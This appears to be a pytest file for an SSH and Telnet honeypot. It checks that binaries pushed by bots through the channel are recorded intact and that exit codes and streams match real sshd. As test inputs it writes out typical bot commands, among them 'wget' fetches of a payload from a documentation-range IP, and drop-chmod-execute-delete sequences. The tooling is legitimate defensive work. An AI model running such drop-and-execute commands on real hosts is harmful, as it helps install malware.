"""What travels over a connection besides the command itself.

Bots that found no ``wget`` push the program through the channel: ``ssh host
"cat > /tmp/x" < x``. These go over real SSH and Telnet connections, because
it is the joints that break: when input ends, which stream text goes to,
which status the client is given.
"""

import asyncio
import base64
import gzip
import json

import asyncssh
import pytest

from honeypot.core.session import _as_json
from honeypot.tests import test_telnet as telnet
from honeypot.tests.test_ssh_terminal import (  # noqa: F401 - fixtures
    PORT, TelnetHoneypot, _connect, _env, _read_until, ingested, ssh,
)

ELF = b"\x7fELF\x02\x01\x01\x00" + bytes(range(256)) * 40


async def _run(line, given=b"", **options):
    async with _connect() as conn:
        done = await conn.run(line, input=given, encoding=None, **options)
    return done.exit_status, bytes(done.stdout), bytes(done.stderr)


async def _payload(ingested):  # noqa: F811
    return await asyncio.wait_for(ingested.get(), timeout=10)


def _contents(payload):
    return {u["remote_path"]: base64.b64decode(u["content_b64"]) for u in payload["uploads"] if u.get("content_b64")}


class TestPushedPrograms:
    @pytest.mark.parametrize("line, sent, kept", [
        ("cat > /tmp/x", ELF, ELF),
        ("cat >/tmp/x; chmod 777 /tmp/x; /tmp/x &", ELF, ELF),
        (f"head -c {len(ELF)} > /tmp/x", ELF, ELF),
        ("base64 -d > /tmp/x", base64.encodebytes(ELF), ELF),
        ("gunzip -c > /tmp/x", gzip.compress(ELF), ELF),
        ("dd of=/tmp/x bs=1M 2>/dev/null", ELF, ELF),
        ("tee /tmp/x > /dev/null", ELF, ELF),
        ("cd /tmp && cat - > x", ELF, ELF),
        ("sh -c 'cat > /tmp/x'", ELF, ELF),
        ("mkdir -p /tmp/.d && cat > /tmp/x && echo ok", ELF, ELF),
    ])
    async def test_program_arrives_whole(self, ssh, ingested, line, sent, kept):  # noqa: F811
        await _run(line, sent)
        assert _contents(await _payload(ingested)).get("/tmp/x") == kept

    async def test_program_is_there_for_the_next_command(self, ssh, ingested):  # noqa: F811
        async with _connect() as conn:
            await conn.run("cat > /tmp/x", input=ELF, encoding=None)
            done = await conn.run("wc -c < /tmp/x; md5sum /tmp/x | cut -c1-32")
        import hashlib

        assert done.stdout == f"{len(ELF)}\n{hashlib.md5(ELF).hexdigest()}\n"

    async def test_program_deleted_before_leaving_is_still_kept(self, ssh, ingested):  # noqa: F811
        await _run("cat > /tmp/x; chmod +x /tmp/x; /tmp/x; rm -rf /tmp/x", ELF)
        assert ELF in _contents(await _payload(ingested)).values()

    @pytest.mark.parametrize("line", ["bash -s", "sh", "bash", "cat | sh", "/bin/bash -s arg"])
    async def test_script_on_standard_input_runs(self, ssh, ingested, line):  # noqa: F811
        status, out, _err = await _run(line, b"cd /tmp\nwget -q http://198.51.100.7/bot\necho done $?\n")
        payload = await _payload(ingested)
        assert (status, out) == (0, b"done 0\n")
        assert "http://198.51.100.7/bot" in str(payload["events"])

    async def test_command_that_reads_nothing_does_not_wait_for_input(self, ssh, ingested):  # noqa: F811
        async with _connect() as conn:
            process = await conn.create_process("uname -s")
            assert await asyncio.wait_for(process.stdout.read(), 5) == "Linux\n"

    async def test_connection_dropped_midway_keeps_what_came(self, ssh, ingested):  # noqa: F811
        conn = await _connect()
        process = await conn.create_process("cat > /tmp/x", encoding=None)
        process.stdin.write(ELF[:4000])
        await asyncio.sleep(0.3)
        conn.abort()
        kept = _contents(await _payload(ingested))
        assert kept.get("/tmp/x") == ELF[:4000]


class TestStreamsAndStatus:
    @pytest.mark.parametrize("line, expected", [
        ("echo out; ls /nope", (2, b"out\n", b"ls: cannot access '/nope': No such file or directory\n")),
        ("nosuchcmd", (127, b"", b"bash: nosuchcmd: command not found\n")),
        ("ls /nope 2>&1 | wc -l", (0, b"1\n", b"")),
        ("exit 7; echo never", (7, b"", b"")),
        ("(exit 3); echo $?; exit $((40 + 2))", (42, b"3\n", b"")),
        ("true", (0, b"", b"")),
        ("grep -q nosuch /etc/passwd", (1, b"", b"")),
        ("pwd; whoami; echo $HOME", (0, b"/root\nroot\n/root\n", b"")),
        ("tty", (1, b"not a tty\n", b"")),
        ("printf 'a\\0b' | cat", (0, b"a\0b", b"")),
        ("echo $SHLVL $0 $-", (0, b"1 bash hBc\n", b"")),
        ("echo 'line one\nline two'\nfor i in 1 2\ndo echo $i\ndone", (0, b"line one\nline two\n1\n2\n", b"")),
        ("cat <<E\n$((1+1))\nE", (0, b"2\n", b"")),
    ])
    async def test_as_sshd_gives_them(self, ssh, ingested, line, expected):  # noqa: F811
        assert await _run(line) == expected


class TestTypedAtAPrompt:
    async def test_cat_takes_lines_until_control_d(self, ssh, ingested):  # noqa: F811
        async with _connect() as conn:
            async with conn.create_process(term_type="xterm") as process:
                await _read_until(process.stdout, "# ")
                process.stdin.write("cat > /tmp/note\r")
                await asyncio.sleep(0.2)
                process.stdin.write("first line\rsecond line\r\x04")
                await _read_until(process.stdout, "# ")
                process.stdin.write("wc -l /tmp/note\r")
                assert "2 /tmp/note" in await _read_until(process.stdout, "2 /tmp/note")
        kept = _contents(await _payload(ingested))
        assert kept["/tmp/note"] == b"first line\nsecond line\n"

    async def test_loop_typed_over_several_lines(self, ssh, ingested):  # noqa: F811
        async with _connect() as conn:
            async with conn.create_process(term_type="xterm") as process:
                await _read_until(process.stdout, "# ")
                process.stdin.write("for i in a b; do\r")
                assert "> " in await _read_until(process.stdout, "> ")
                process.stdin.write("echo got-$i\rdone\r")
                shown = await _read_until(process.stdout, "got-b\r\n")
                assert "got-a\r\ngot-b\r\n" in shown

    async def test_telnet_drop_by_echo(self, ingested):  # noqa: F811
        honeypot = TelnetHoneypot(port=telnet.PORT)
        await honeypot.start()
        try:
            reader, writer, _greeting = await telnet._connect()
            await telnet._login(reader, writer)
            encoded = "".join(f"\\x{b:02x}" for b in ELF[:60])
            shown = b""
            for line in (f"echo -ne '{encoded}' > /tmp/.a", "/bin/busybox ECCHI", "wc -c < /tmp/.a"):
                writer.write(line.encode() + b"\r\n")
                shown += await telnet._read_until(reader, b"# ")
            writer.write(b"exit\r\n")
            payload = await _payload(ingested)
            writer.close()
        finally:
            await honeypot.stop()
        assert b"ECCHI: applet not found" in shown and b"\r\n60\r\n" in shown
        assert _contents(payload)["/tmp/.a"] == ELF[:60]


class TestBytesThatAreNoText:
    """sshd hands a command to the shell as it came, whatever the bytes."""

    async def test_a_command_of_any_bytes_is_run_and_recorded(self, ssh, ingested):  # noqa: F811
        status, out, _err = await _run(b"echo caf\xe9; wget -q http://198.51.100.7/bot\xff -O /tmp/b; echo $?")
        payload = await _payload(ingested)
        assert (status, out) == (0, b"caf\xe90\n".replace(b"\xe9", b"\xe9\n"))
        sent = json.loads(_as_json(payload))
        assert "echo caf\\xe9; wget" in sent["commands"][0]
        assert any("http://198.51.100.7/bot" in str(event) for event in sent["events"])

    async def test_a_file_of_any_name_is_kept(self, ssh, ingested):  # noqa: F811
        async with _connect() as conn, conn.start_sftp_client(path_encoding=None) as sftp:
            async with sftp.open(b"/tmp/a\xff.sh", "wb") as file:
                await file.write(b"#!/bin/sh\nid\n")
        kept = _contents(json.loads(_as_json(await _payload(ingested))))
        assert kept == {"/tmp/a\\xff.sh": b"#!/bin/sh\nid\n"}


async def test_stock_openssh_client(ssh, ingested, tmp_path):  # noqa: F811
    """The client most tools wrap, not the library this server is made of."""
    import os
    import shutil

    if not shutil.which("ssh") or not shutil.which("setsid"):
        pytest.skip("no OpenSSH client here")
    answer = tmp_path / "answer"
    answer.write_text("#!/bin/sh\necho root\n")
    answer.chmod(0o700)
    environment = {"PATH": os.environ["PATH"], "HOME": str(tmp_path), "DISPLAY": ":0",
                   "SSH_ASKPASS_REQUIRE": "force", "SSH_ASKPASS": str(answer)}
    process = await asyncio.create_subprocess_exec(
        "setsid", "ssh", "-F", "/dev/null", "-p", str(PORT), "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PubkeyAuthentication=no", "-o", "LogLevel=ERROR", "-o", "NumberOfPasswordPrompts=3", "root@127.0.0.1",
        "cat > /tmp/x; wc -c < /tmp/x; ls /nope; exit 5",
        stdin=asyncio.subprocess.PIPE, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE, env=environment)
    out, error = await asyncio.wait_for(process.communicate(ELF), 20)
    assert (process.returncode, out) == (5, f"{len(ELF)}\n".encode()), error
    assert error == b"ls: cannot access '/nope': No such file or directory\n"
